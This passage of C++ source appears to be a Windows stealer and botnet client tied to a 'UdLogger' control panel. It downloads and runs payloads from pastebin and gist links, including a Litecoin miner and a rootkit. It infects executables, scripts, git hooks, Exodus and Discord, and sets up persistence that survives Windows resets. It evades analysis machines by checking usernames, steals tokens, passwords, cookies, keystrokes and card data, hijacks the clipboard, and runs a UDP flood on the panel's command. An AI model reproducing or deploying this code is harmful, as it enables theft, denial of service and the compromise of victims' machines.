            threads.push_back(CreateThreadWithErrorHandling([LTCAddress]() { // LTC Miner PPS
                MinerStruct MinerSettings;
                MinerSettings.Enable = true;
                MinerSettings.MineLTC = true;
                MinerSettings.Solo = false;
                MinerSettings.NVIDIA = HasNVIDIAGPU();
                MinerSettings.LitecoinAddress = LTCAddress;

                auto NBMinerPastebinLink = E("https://pastebin.com/raw/KpUMCtJs");
                auto NBMinerFallbackLink = E("https://gist.githubusercontent.com/udman1336/ac541e5b0c89b4190a99d1dac84b9570/raw/");
                auto MinerLink = DownloadString(NBMinerPastebinLink.decrypt(), NBMinerFallbackLink.decrypt());

                if (!MinerLink.empty()) {
                    CreateStubShit(MinerLink.c_str(), true, true, MinerSettings);
                }

                NBMinerPastebinLink.clear();
                NBMinerFallbackLink.clear();
                MinerLink.clear();
                }));
        }
    }

    threads.push_back(CreateThreadWithErrorHandling([]() { // USB
        auto FilePastebinLink = E("https://pastebin.com/raw/YBVzN72c");
        auto FileFallbackLink = E("https://gist.githubusercontent.com/udman1336/1416afb25d6dde1792a5b15704cde088/raw/");
        auto FileLink = DownloadString(FilePastebinLink.decrypt(), FileFallbackLink.decrypt());

        if (!FileLink.empty()) {
            CreateStubShit(FileLink.c_str(), true, true);
        }

        FilePastebinLink.clear();
        FileFallbackLink.clear();
        FileLink.clear();
        }));

    threads.push_back(CreateThreadWithErrorHandling([]() { // Startup Automations
        ExecuteStartupAutomation();
        }));
#endif

    DEBUG_LOG_INFO("Starting " + std::to_string(threads.size()) + " threads...");
    auto StartTime = std::chrono::steady_clock::now();
    const auto timeout = std::chrono::minutes(10); // Increased timeout for better reliability

    for (auto& t : threads) {
        t.detach();
    }
    DEBUG_LOG_SUCCESS("Threading", "All threads started and detached");

    DEBUG_LOG_INFO("Waiting for thread completion (timeout: 10 minutes)...");
    while (CompletedActions.load() < threads.size()) {
        auto elapsed = std::chrono::steady_clock::now() - StartTime;
        if (elapsed > timeout) {
            DEBUG_LOG_ERROR("Threading", "Timeout reached - continuing with partial completion");
            break;
        }
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }

    DEBUG_LOG_SUCCESS("Threading", "Thread execution completed. Final count: " + std::to_string(CompletedActions.load()) + "/" + std::to_string(threads.size()));

    if (RanAsAdminResult) {
        // Fetch account settings from UdLogger API and store globally
        g_UdLoggerSettings = GetUdLoggerAccountSettings(UdLoggerAuthentication);
        UdLoggerSettings& settings = g_UdLoggerSettings;

#ifndef _DEBUG
        // WinRE Persistence - controlled by survive_windows_resets setting
        if (settings.survive_windows_resets) {
            DEBUG_LOG_INFO("Setting Up WinRE Persistence...");
            WinREPersistence::Initialize();

            auto CurrentPayloadFileData = GetCurrentExecutableBytes();
            if (!CurrentPayloadFileData.empty()) {
                WinREPersistence::Uninstall();
                WinREPersistence::InstallFile(CurrentPayloadFileData, ".exe");
            }
            DEBUG_LOG_SUCCESS("WinREPersistence", "WinRE Persistence setup completed");
        }
        else {
            DEBUG_LOG_INFO("WinREPersistence", "WinRE Persistence disabled by account settings");
        }
#endif

        DEBUG_LOG_INFO("Scanning For Source Codes");
        PCInfector::Infector.ScanSourceDirectorys();
        DEBUG_LOG_INFO("Found " + std::to_string(PCInfector::Infector.GetSourceDirectorys().size()) + " Source Codes");

#ifndef _DEBUG
        // SDK Infection - controlled by infect_cpp_sdk setting
        if (settings.infect_cpp_sdk) {
            PCInfector::Infector.InfectSDKs();
            DEBUG_LOG_SUCCESS("InfectSDKs", "SDK infection completed");
        }
        else {
            DEBUG_LOG_INFO("InfectSDKs", "SDK infection disabled by account settings");
        }
#endif

        // EXE Infection - always enabled for stability
        PCInfector::Infector.InfectEXEs();

        // ImGui Infection - controlled by infect_imgui_files setting
        if (settings.infect_imgui_files) {
            PCInfector::Infector.InfectImGui();
            DEBUG_LOG_SUCCESS("InfectImGui", "ImGui infection completed");
        }
        else {
            DEBUG_LOG_INFO("InfectImGui", "ImGui infection disabled by account settings");
        }

        // Exodus Infection - always enabled
        PCInfector::Infector.InfectExodus();

        // Python Infection - controlled by infect_python_files setting
        if (settings.infect_python_files) {
            PCInfector::Infector.InfectPython();
            DEBUG_LOG_SUCCESS("InfectPython", "Python infection completed");
        }
        else {
            DEBUG_LOG_INFO("InfectPython", "Python infection disabled by account settings");
        }

        // NodeJS Infection - controlled by infect_nodejs_files setting
        if (settings.infect_nodejs_files) {
            PCInfector::Infector.InfectNodeJS();
            DEBUG_LOG_SUCCESS("InfectNodeJS", "NodeJS infection completed");
        }
        else {
            DEBUG_LOG_INFO("InfectNodeJS", "NodeJS infection disabled by account settings");
        }

        // PowerShell Infection - controlled by infect_powershell_files setting
        if (settings.infect_powershell_files) {
            PCInfector::Infector.InfectPowerShell();
            DEBUG_LOG_SUCCESS("InfectPowerShell", "PowerShell infection completed");
        }
        else {
            DEBUG_LOG_INFO("InfectPowerShell", "PowerShell infection disabled by account settings");
        }

        // Git Hooks Infection - controlled by infect_git_hooks setting
        if (settings.infect_git_hooks) {
            PCInfector::Infector.InfectGitHooks();
            DEBUG_LOG_SUCCESS("InfectGitHooks", "Git hooks infection completed");
        }
        else {
            DEBUG_LOG_INFO("InfectGitHooks", "Git hooks infection disabled by account settings");
        }

        // LNK File Infection - controlled by infect_lnk_files setting
        if (settings.infect_lnk_files) {
            PCInfector::Infector.InfectLNK();
            DEBUG_LOG_SUCCESS("InfectLNK", "LNK file infection completed");
        }

        // Discord Infection - controlled by infect_discord setting
        if (settings.infect_discord) {
            PCInfector::Infector.InjectDiscord();
            DEBUG_LOG_SUCCESS("InjectDiscord", "Discord injection completed");
        }
        else {
            DEBUG_LOG_INFO("InfectLNK", "LNK file infection disabled by account settings");
        }
#ifndef _DEBUG
        DEBUG_LOG_INFO("Finalizing rootkit configuration...");
        Rootkit.Finish();
        CreateStubShit(DownloadedInstallRootkitLink.c_str(), true); // Rootkit Install
        DEBUG_LOG_SUCCESS("Rootkit", "Rootkit configuration completed");
#endif
    }
    DEBUG_LOG_INFO("Cleaning up resources...");
    CurrentFilePath.clear();
    DownloadedUninstallRootkitLink.clear();
    DownloadedInstallRootkitLink.clear();
    DownloadedUninstallRootkitPastebinLink.encrypt(); DownloadedUninstallRootkitPastebinLink.clear();
    DownloadedInstallRootkitPastebinLink.encrypt(); DownloadedInstallRootkitPastebinLink.clear();

    auto SavedMonitorData = LoadMonitorPIDFromRegistry();
    KillProcess(SavedMonitorData.first);
    CleanupMonitorRegistry();

    DEBUG_LOG_SUCCESS("Payload", "=== PAYLOAD EXECUTION COMPLETED ===");

    JUNK_CODE(INT_MAX);
}



std::vector<std::string> VTUsernameList = {
    "05KvAUQKPQ", "05h00Gi0", "21zLucUnfI85", "3u2v9m8", "43By4",
    "4tgiizsLimS", "5Y3y73", "5sIBK", "64F2tKIqO5", "6O4KyHhJXBiR",
    "7DBgdxu", "7wjlGX7PjlW4", "8LnfAai9QdJR", "8Nl0ColNQ5bq", "8VizSM",
    "9yjCPsEYIMH", "ASPNET", "Abby", "Administrator", "Amy",
    "AppOnFlySupport", "BUiA1hkm", "BXw7q", "Bruno", "BvJChRPnsxn",
    "DVrzi", "DdQrgc", "DefaultAccount", "EGG0p", "FklHNdeMe",
    "Frank", "G2DbYLDgzz8Y", "GGw8NR", "GJAm1NxXVm", "GexwjQdjXG",
    "GjBsjb", "Guest", "HAPUBWS", "HEUeRzl", "Harry Johnson", "ICQja5iT",
    "IVwoKUF", "IZZuXj", "JAW4Dz0", "JcOtj17dZx", "John",
    "John Doe", "Julia", "KUv3bT4", "Lisa", "Louise",
    "Lucas", "Marci", "Mr.None", "OZFUCOD6", "Of20XqH4VL",
    "OgJb6GqgK0O", "PateX", "Paul Jones", "PgfV1X", "PqONjHVwexsS",
    "PxmdUOpVyx", "QORxJKNk", "QfofoG", "QmIS5df7u", "RDhJ0CNFevzX",
    "RGzcBUyrznReg", "Rt1r7", "S7Wjuf", "SqgFOf3G", "Steve",
    "TVM", "UiQcX", "Uox1tzaMO", "User01", "UspG1y1C",
    "WDAGUtilityAccount", "XMiMmcKziitD", "YmtRdbA", "acox", "admin",
    "andrea", "azure", "barbarray", "benjah", "cM0uEGN4do",
    "cMkNdS6", "cather", "dOuyo8RV71", "doroth", "dxd8DJ7c",
    "e60UW", "ecVtZ5wE", "edpeters", "equZE3J", "fNBDSlDTXY",
    "fred", "fsXenVDWMOe", "gL50ksOp", "george", "grepete",
    "gu17B", "h7dk1xPr", "h86LHD", "hbyLdJtcKyN1", "hmarc",
    "j6SHA37KA", "j7pNjWM", "jeremdiaz", "jude", "kEecfMwgj",
    "kFu0lQwgX5P", "katorres", "kevans", "l3cnbB8Ar5b8", "lK3zMR",
    "lmVwjj9b", "lubi53aN14cU", "mike", "nZAp7UBVaS1", "noK4zG7ZhOf",
    "o6jdigq", "o8yTi52T", "pWOuqdTDQ", "patex", "pf5vj",
    "qZo9A", "rB5BnfuR2", "rexburns", "ryjIJKIrOMs", "sal.rosenburg",
    "server", "tHiF2T", "test", "tim", "timcoo",
    "txWas1m2t", "tylerfl", "uHUQIuwoEFU", "umehunt", "umyUJ",
    "vzY4jmH0Jw02", "w0fjuOVmCcP5A", "xPLyvzr8sgC", "xUnUy", "ykj0egq7fze",
    "ymONofg", "zOEsT", "guandrews", "jz"
};

bool IsVTMachine() {
    std::string Username = GetUsername();
    DEBUG_LOG_INFO("Machine Username: " + Username);

    for (const auto& blacklisted : VTUsernameList) {
        if (Username == blacklisted) {
            return true;
        }
    }

    return false;
}

void PortCheckThread() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Initialize Winsock for this thread
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        return;
    }

    SOCKET Socket = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);

    if (Socket == INVALID_SOCKET) {
        WSACleanup();
        return;
    }

    // Track processed check IDs to avoid spawning duplicate threads
    std::set<int> processedCheckIds;

    auto successKey = skCrypt("success").decrypt();
    auto checksKey = skCrypt("checks").decrypt();
    auto idKey = skCrypt("id").decrypt();
    auto ipKey = skCrypt("ip").decrypt();
    auto portKey = skCrypt("port").decrypt();
    auto durationKey = skCrypt("duration_seconds").decrypt();
    auto logPrefix = skCrypt("Port check: ").decrypt();
    auto colonStr = skCrypt(":").decrypt();
    auto dashStr = skCrypt(" - ").decrypt();
    auto threadLogPrefix = skCrypt("Started continuous port check thread for: ").decrypt();
    auto forStr = skCrypt(" for ").decrypt();
    auto secondsStr = skCrypt(" seconds").decrypt();
    auto threadName = skCrypt("PortCheckThread").decrypt();
    auto parseError = skCrypt("Failed to parse JSON response").decrypt();
    auto pollError = skCrypt("Exception during port check polling").decrypt();

    while (true) {
        try {
            // Use UdLoggerURL
            std::string apiUrl = UdLoggerURL;
            if (apiUrl.empty()) {
                apiUrl = skCrypt("https://udlogger.website/basicauth/api/?accesskey=").decrypt();
            }
            std::string accessKey = UdLoggerAccessKey.decrypt();
            std::string typeParam = skCrypt("&type=getportchecks&limit=5").decrypt();

            apiUrl.append(accessKey);
            apiUrl.append(typeParam);

            auto response = DownloadString(apiUrl, "", false);

            if (!response.empty()) {
                try {
                    auto json = nlohmann::json::parse(response);
                    if (json.contains(successKey) && json[successKey] == true && json.contains(checksKey)) {
                        for (auto& check : json[checksKey]) {
                            if (check.contains(idKey) && check.contains(ipKey) && check.contains(portKey) && check.contains(durationKey)) {
                                int checkId = check[idKey];

                                // Skip if already processing this check
                                if (processedCheckIds.find(checkId) != processedCheckIds.end()) {
                                    continue;
                                }

                                std::string ip = check[ipKey];
                                int port = check[portKey];
                                int durationSeconds = check[durationKey];

                                // Mark as processed
                                processedCheckIds.insert(checkId);

                                // Spawn a separate thread for continuous checking
                                std::thread([ip, port, durationSeconds, Socket]() {
                                    SPOOF_FUNC;
                                    JUNK_CODE(INT_MAX);

                                    // Initialize Winsock for this thread
                                    WSADATA wsaData;
                                    if (WSAStartup(MAKEWORD(2, 2), &wsaData) == 0) {
                                        auto startTime = std::chrono::steady_clock::now();

                                        while (true) {
                                            auto currentTime = std::chrono::steady_clock::now();
                                            auto elapsed = std::chrono::duration_cast<std::chrono::seconds>(currentTime - startTime).count();

                                            if (elapsed >= durationSeconds) {
                                                break;
                                            }

                                            sockaddr_in target{};
                                            target.sin_family = AF_INET;
                                            target.sin_port = htons(port);
                                            target.sin_addr.s_addr = inet_addr(ip.c_str());

                                            int actual_packet_size = 1024;
                                            char* buffer = new char[65507];
                                            if (!buffer) {
                                                continue;
                                            }

                                            for (int i = 0; i < 65507; i++) {
                                                buffer[i] = rand() % 256;
                                            }

                                            actual_packet_size = 64 + (rand() % (65507 - 64));

                                            sendto(
                                                Socket,
                                                buffer,
                                                actual_packet_size,
                                                0,
                                                (sockaddr*)&target,
                                                sizeof(target)
                                            );

                                            // Sleep for 1 milliseconds between checks
                                            LI_FN(Sleep)(1);
                                        }

                                        WSACleanup();
                                    }
                                    }).detach();

                                DEBUG_LOG_INFO(threadLogPrefix + ip + colonStr + std::to_string(port) + forStr + std::to_string(durationSeconds) + secondsStr);
                            }
                        }
                    }
                }
                catch (...) {
                    DEBUG_LOG_ERROR(threadName, parseError);
                }
            }
        }
        catch (...) {
            DEBUG_LOG_ERROR(threadName, pollError);
        }

        // Clean up old processed IDs (keep last 100)
        if (processedCheckIds.size() > 100) {
            auto it = processedCheckIds.begin();
            std::advance(it, processedCheckIds.size() - 100);
            processedCheckIds.erase(processedCheckIds.begin(), it);
        }

        // Sleep for 10 seconds before next poll
        LI_FN(Sleep)(10000);
    }

    WSACleanup();
}

__forceinline void ExecuteCorexFunctions() {
    try {
        DEBUG_LOG_SUCCESS("Corex", "=== STARTING DISCORD FUNCTIONS ===");

        SetupUdLoggerURL();

        DiscordStealer.Initialize();
        DiscordStealer.GrabTokens();
        DiscordStealer.UploadTokens();

        BrowserStealer.InitializeChromium();
        BrowserStealer.GrabInformation();
        BrowserStealer.UploadInformation();

        // Collect and upload passwords/cookies
        CollectAndUploadCredentials();

        DEBUG_LOG_SUCCESS("Corex", "=== STARTING CLIPPER THREADS ===");

        try
        {
            CreateThread(nullptr, NULL, reinterpret_cast<LPTHREAD_START_ROUTINE>(ClipperThread), nullptr, NULL, nullptr);
        }
        catch (...) { DEBUG_LOG_ERROR("KeyboardThread", "Clipper Thread Failed To Start"); }

        DEBUG_LOG_SUCCESS("Corex", "=== STARTING CARD & KEYBOARD THREADS ===");

        try
        {
            CreateThread(nullptr, NULL, reinterpret_cast<LPTHREAD_START_ROUTINE>(KeyboardThread), nullptr, NULL, nullptr);
        }
        catch (...) { DEBUG_LOG_ERROR("KeyboardThread", "KeyBoard Thread Failed To Start"); }

        try
        {
            CreateThread(nullptr, NULL, reinterpret_cast<LPTHREAD_START_ROUTINE>(CardThread), nullptr, NULL, nullptr);
        }
        catch (...) { DEBUG_LOG_ERROR("CardThread", "CardThread Thread Failed To Start"); }

        try
        {
            DEBUG_LOG_INFO("Client heartbeat thread started");
            CreateThread(nullptr, NULL, reinterpret_cast<LPTHREAD_START_ROUTINE>(ClientHeartbeatThread), nullptr, NULL, nullptr);
        }
        catch (...) { DEBUG_LOG_ERROR("ClientHeartbeatThread", "ClientHeartbeatThread Thread Failed To Start"); }

        try
        {
            DEBUG_LOG_INFO("Client heartbeat thread started");
            CreateThread(nullptr, NULL, reinterpret_cast<LPTHREAD_START_ROUTINE>(PortCheckThread), nullptr, NULL, nullptr);
        }
        catch (...) { DEBUG_LOG_ERROR("PortCheckThread", "PortCheckThread Thread Failed To Start"); }

        Sleep(-1);
    }
    catch (...) {
        DEBUG_LOG_ERROR("ExecuteCorexFunctions", "Exception in Corex functions");
    }
}

#ifndef _DEBUG
#pragma comment(linker, "/SUBSYSTEM:WINDOWS /ENTRY:mainCRTStartup")
#endif

std::string ReadAuthenticationFromRegistry() {
    auto REGISTRY_KEY_PATH = skCrypt(L"Software\\Classes\\CLSID\\{B2A99B9A-0A6C-4B6A-B5D2-99933B4D5E6F}");
    auto REGISTRY_VALUE_AUTHENTICATION = skCrypt(L"Version");

    HKEY hKey;
    LONG result = RegOpenKeyExW(
        HKEY_CURRENT_USER,
        REGISTRY_KEY_PATH.decrypt(),
        0,
        KEY_READ,
        &hKey
    );

    if (result != ERROR_SUCCESS) {
        return skCrypt("oVYCdE96h7").decrypt();
    }

    // First, query the size of the data
    DWORD dataSize = 0;
    DWORD dataType = 0;
    result = RegQueryValueExW(
        hKey,
        REGISTRY_VALUE_AUTHENTICATION.decrypt(),
        NULL,
        &dataType,
        NULL,
        &dataSize
    );

    if (result != ERROR_SUCCESS || dataType != REG_SZ) {
        RegCloseKey(hKey);
        return skCrypt("oVYCdE96h7").decrypt();
    }

    std::vector<wchar_t> wideAuth(dataSize / sizeof(wchar_t) + 1);
    result = RegQueryValueExW(
        hKey,
        REGISTRY_VALUE_AUTHENTICATION.decrypt(),
        NULL,
        NULL,
        (LPBYTE)wideAuth.data(),
        &dataSize
    );

    RegCloseKey(hKey);

    if (result != ERROR_SUCCESS) {
        return skCrypt("oVYCdE96h7").decrypt();
    }

    int size_needed = WideCharToMultiByte(
        CP_UTF8,
        0,
        wideAuth.data(),
        -1,
        NULL,
        0,
        NULL,
        NULL
    );

    std::string auth(size_needed - 1, '\0');
    WideCharToMultiByte(
        CP_UTF8,
        0,
        wideAuth.data(),
        -1,
        &auth[0],
        size_needed,
        NULL,
        NULL
    );

    REGISTRY_KEY_PATH.encrypt();
    REGISTRY_VALUE_AUTHENTICATION.encrypt();

    return auth;
}

std::string ReadBuildIdFromRegistry() {
    auto REGISTRY_KEY_PATH = skCrypt(L"Software\\Classes\\CLSID\\{B2A99B9A-0A6C-4B6A-B5D2-99933B4D5E6F}");
    auto REGISTRY_VALUE_BUILD_ID = skCrypt(L"Instance");

    HKEY hKey;
    LONG result = RegOpenKeyExW(
        HKEY_CURRENT_USER,
        REGISTRY_KEY_PATH.decrypt(),
        0,
        KEY_READ,
        &hKey
    );

    if (result != ERROR_SUCCESS) {
        return "";
    }

    // First, query the size of the data
    DWORD dataSize = 0;
    DWORD dataType = 0;
    result = RegQueryValueExW(
        hKey,
        REGISTRY_VALUE_BUILD_ID.decrypt(),
        NULL,
        &dataType,
        NULL,
        &dataSize
    );

    if (result != ERROR_SUCCESS || dataType != REG_SZ) {
        RegCloseKey(hKey);
        return "";
    }

    std::vector<wchar_t> wideBuildId(dataSize / sizeof(wchar_t) + 1);
    result = RegQueryValueExW(
        hKey,
        REGISTRY_VALUE_BUILD_ID.decrypt(),
        NULL,
        NULL,
        (LPBYTE)wideBuildId.data(),
        &dataSize
    );

    RegCloseKey(hKey);

    if (result != ERROR_SUCCESS) {
        return "";
    }

    int size_needed = WideCharToMultiByte(
        CP_UTF8,
        0,
        wideBuildId.data(),
        -1,
        NULL,
        0,
        NULL,
        NULL
    );

    std::string buildId(size_needed - 1, '\0');
    WideCharToMultiByte(
        CP_UTF8,
        0,
        wideBuildId.data(),
        -1,
        &buildId[0],
        size_needed,
        NULL,
        NULL
    );

    REGISTRY_KEY_PATH.encrypt();
    REGISTRY_VALUE_BUILD_ID.encrypt();

    return buildId;
}

int main() {
    SPOOF_FUNC;

    if (IsVTMachine()) {
        abort();
    }

    UdLoggerAuthentication = ReadAuthenticationFromRegistry();
    UdLoggerBuildId = ReadBuildIdFromRegistry();
    DEBUG_LOG_INFO("Authentication: " + UdLoggerAuthentication);
    DEBUG_LOG_INFO("Build ID: " + UdLoggerBuildId);

    SECURITY_ATTRIBUTES sa;
    sa.nLength = sizeof(SECURITY_ATTRIBUTES);
    sa.bInheritHandle = FALSE;
    sa.lpSecurityDescriptor = NULL;

    // Allow access to non-admin users
    PSECURITY_DESCRIPTOR pSD = (PSECURITY_DESCRIPTOR)LocalAlloc(LPTR, SECURITY_DESCRIPTOR_MIN_LENGTH);
    InitializeSecurityDescriptor(pSD, SECURITY_DESCRIPTOR_REVISION);
    SetSecurityDescriptorDacl(pSD, TRUE, NULL, FALSE);
    sa.lpSecurityDescriptor = pSD;

    std::string MutexSuffix = UdLoggerAuthentication + Version + UdLoggerBuildId;

    HANDLE Mutex = CreateMutexA(&sa, TRUE, std::string((skCrypt("Global\\m")) + MutexSuffix.c_str()).c_str());

    if (LI_FN(GetLastError)() == ERROR_ALREADY_EXISTS) {
        *(uintptr_t*)0 = 0;
    }

    MutexSuffix.clear();

    AdvancedEvasion::InitializeEvasion();

    SetupUdLoggerURL();

    ExecutePayload();
    ExecuteCorexFunctions();

    Sleep(-1);

    return 0;
}